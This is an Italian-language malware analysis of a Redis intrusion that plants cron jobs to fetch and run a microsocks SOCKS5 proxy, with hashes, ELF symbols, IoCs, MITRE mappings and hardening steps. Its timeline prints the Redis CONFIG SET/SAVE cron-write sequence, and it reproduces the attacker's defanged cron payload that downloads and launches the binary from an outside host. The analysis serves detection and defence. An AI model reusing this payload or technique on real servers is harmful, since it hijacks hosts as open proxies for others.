# 14 — Redis `a4hunt` / `.a4m2` (`microsocks` Proxyjacking)

> **Nota difensiva:** Solo analisi statica e telemetria passiva. Il binario ELF originale è conservato in quarantena (`chmod 0444`) nell'archivio locale e non è distribuito nel repository pubblico.

---

## 1. Identificativi del campione

| Campo | Valore |
|---|---|
| **Nome file catturato** | `f3a9f3c62cf1fb37_redis_microsocks.elf` |
| **Dimensione** | `1,200,264` byte (`1.14 MiB`) |
| **Formato** | `ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux), statically linked, not stripped` |
| **SHA-256** | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` |
| **SHA-1** | `04b2a5d184706947d6620374f57d4295bf8518a3` |
| **MD5** | `e83ea54141b53178c4bc4a4150a1e0e5` |
| **GNU BuildID (SHA-1)** | `d9aae1fd3b4c42378a3140906564a437b03fc534` |
| **Compilatore (`.comment`)** | `GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0` |
| **Sorgente compilato (`STT_FILE`)** | `sockssrv.c` (`rofl0r/microsocks` v1.0.5+) |
| **VirusTotal** | https://www.virustotal.com/gui/file/f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0 |

### Sezioni ELF principali (`32` sezioni totali)

| Sezione | Indirizzo VMA | Offset | Dimensione | Note |
|---|---:|---:|---:|---|
| `.text` | `0x00401200` | `0x001200` | `0x0cca68` (`838,248 B`) | `~6 KB` codice applicativo (`0x401880`–`0x402fa0`), resto `glibc` statica |
| `.rodata` | `0x004d0000` | `0x0d0000` | `0x01f514` (`128,276 B`) | Stringhe `microsocks` in `0x4d0007`–`0x4d0594` |
| `.eh_frame` | `0x004ef518` | `0x0ef518` | `0x011388` (`70,536 B`) | Metadati unwind |

---

## 2. Telemetria e Timeline dell'Attacco (`2026-12-07`, Redis `6379/tcp`)

- **IP Sorgente / Payload Server**: `54.86.87[.]30` (`ec2-54-86-87-30.compute-1.amazonaws.com`, AWS `us-east-1`)
- **URL di staging**: `hxxp://54.86.87[.]30:8899/microsocks`

| Timestamp (UTC) | Fase | Comando Redis osservato |
|---|---|---|
| `16:06:35.976Z` | Recon | `INFO server` → `CONFIG GET dir` → `CONFIG GET dbfilename` |
| `16:06:42.238Z` | Ondata 1 (`/etc/cron.d`) | `CONFIG SET dir /etc/cron.d` → `CONFIG SET dbfilename a4hunt` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:48.525Z` | Ondata 1 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `CONFIG SET dbfilename root` → `SET a4x <cron_v1>` → `SAVE` |
| `16:06:55.713Z` | Ondata 1 (`crontabs`) | `CONFIG SET dir /var/spool/cron/crontabs` → `CONFIG SET dbfilename root` → `SAVE` |
| `16:28:21.997Z` | Ondata 2 (lockfile) | `CONFIG SET dir /etc/cron.d` → `SET a4x <cron_v2>` → `SAVE` |
| `16:28:28.045Z` | Ondata 2 (`/var/spool/cron`) | `CONFIG SET dir /var/spool/cron` → `SET a4x <cron_v2>` → `SAVE` |

### Differenza tra Ondata 1 (`16:06Z`) e Ondata 2 (`16:28Z`)

- **Ondata 1 (`pgrep` guard)**:
  ```sh
  SHELL=/bin/sh
  PATH=/usr/bin:/bin
  * * * * * root if ! pgrep -f 'a4m2 -p 23448' >/dev/null 2>&1; then \
    pkill -f 'a4m -p 23448' >/dev/null 2>&1; \
    F=/var/tmp/.a4m2; \
    (wget -qO $F hxxp://54.86.87[.]30:8899/microsocks || curl -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks) >/dev/null 2>&1; \
    chmod +x $F 2>/dev/null; \
    for P in /var/tmp /root /opt /usr/local/bin /dev/shm /tmp; do \
      cp $F $P/.a4m2 2>/dev/null; chmod +x $P/.a4m2 2>/dev/null; \
      ( if command -v setsid >/dev/null 2>&1; then setsid $P/.a4m2 -p 23448 >/dev/null 2>&1 & \
        else nohup $P/.a4m2 -p 23448 >/dev/null 2>&1 & fi ); \
    done; fi
  ```
- **Ondata 2 (file sentinella `M=/var/tmp/.a4m2.23448`)**: sostituisce `if ! pgrep -f 'a4m2 -p 23448'` con `M=/var/tmp/.a4m2.23448; if [ ! -f $M ]; then pkill -f '[.]a4m -p 23448' ...` per evitare riavvii ripetuti su container minimali privi di `pgrep`.
- **Impatto**: `microsocks` viene avviato **senza `-u` né `-P`**, esponendo un **proxy SOCKS5 non autenticato su `0.0.0.0:23448`** (proxyjacking / anonimizzazione traffico).

---

## 3. Analisi Statica e Mappa Simboli (`nm -n -S` + `objdump`)

Il binario non è strippato: tutte le 22 funzioni/simboli applicativi occupano solo `~6 KB` e corrispondono esattamente a `rofl0r/microsocks` upstream (nessuna backdoor, nessun beacon C2, nessuna credenziale hardcoded).

| Indirizzo | Size | Simbolo | Modulo ricostruito |
|---|---:|---|---|
| `0x401200` | `0x009` | `handshake.cold` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x401880` | `0x59a` | `main` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x401f50` | `0x09b` | `resolve` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x401ff0` | `0x0d6` | `resolve_sa` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4020d0` | `0x02a` | `bindtoip` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402100` | `0x059` | `server_waitclient` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x402160` | `0x18f` | `server_setup` | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |
| `0x4022f0` | `0x097` | `is_in_authed_list` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402390` | `0x152` | `copyloop` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x4024f0` | `0x022` | `zero_arg` | [01_main_and_cli.c](modules/01_main_and_cli.c) |
| `0x402520` | `0x75c` | `handshake` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402c80` | `0x042` | `clientthread` | [02_socks5_handshake_and_relay.c](modules/02_socks5_handshake_and_relay.c) |
| `0x402cd0`–`0x402f40` | `0x2d0` | `sblist_*` (`10` fn) | [03_server_and_sblist.c](modules/03_server_and_sblist.c) |

### Stringhe chiave in `.rodata` (`0x4d0007`–`0x4d0558`)

| Offset VMA | Stringa |
|---|---|
| `0x4d001b` | `0.0.0.0` |
| `0x4d0040` | `:1qb:t:i:p:u:P:w:` |
| `0x4d00a0` | `client[%d] %s: connected to %s:%d` |
| `0x4d00f0` | `MicroSocks SOCKS5 Server` |
| `0x4d0122` | `usage: microsocks -1 -q -t timeout -i listenip -p port -u user -P pass -b bindaddr -w ips` |
| `0x4d0500` | `error: user and pass must be used together` |
| `0x4d0558` | `error: -1/-w options must be used together with user/pass` |

---

## 4. IoC, MITRE ATT&CK e Mitigazione

### Indicatori di Compromissione (IoC)

| Tipo | Indicatore | Ruolo |
|---|---|---|
| IPv4 | `54.86.87[.]30` | Staging HTTP (`:8899`) e scanner Redis (`:6379`) |
| PTR | `ec2-54-86-87-30.compute-1.amazonaws.com` | Infrastruttura AWS EC2 (`us-east-1`) |
| URL | `hxxp://54.86.87[.]30:8899/microsocks` | Distribuzione binario `microsocks` |
| SHA-256 | `f3a9f3c62cf1fb3756996f6aa02aec4a83b31e84a11ff28987db912d527fc7a0` | Binario ELF x86-64 statico |
| Artefatti host | `/etc/cron.d/a4hunt`, `/var/tmp/.a4m2`, `/var/tmp/.a4m2.23448`, porta `23448/tcp` | Persistenza cron e proxy SOCKS5 |

### MITRE ATT&CK
- **`T1190`** (Exploit Public-Facing Application) — Redis esposto senza autenticazione.
- **`T1053.003`** (Scheduled Task/Job: Cron) — `CONFIG SET dir` + `SAVE` in `/etc/cron.d/a4hunt` e `/var/spool/cron/root`.
- **`T1090.001`** (Internal Proxy) — Deploy di proxy SOCKS5 aperto (`microsocks -p 23448`).
- **`T1036.005`** (Masquerading) — Binario copiato come `.a4m2` in 6 directory (`/var/tmp`, `/root`, `/opt`, `/usr/local/bin`, `/dev/shm`, `/tmp`).

### Hardening & Detection
- Vincolare Redis a `127.0.0.1`, impostare `requirepass` / ACL e rinominare/disabilitare `CONFIG` (`rename-command CONFIG ""`).
- Applicare la regola YARA [`../yara/redis_a4hunt_microsocks.yar`](../yara/redis_a4hunt_microsocks.yar).
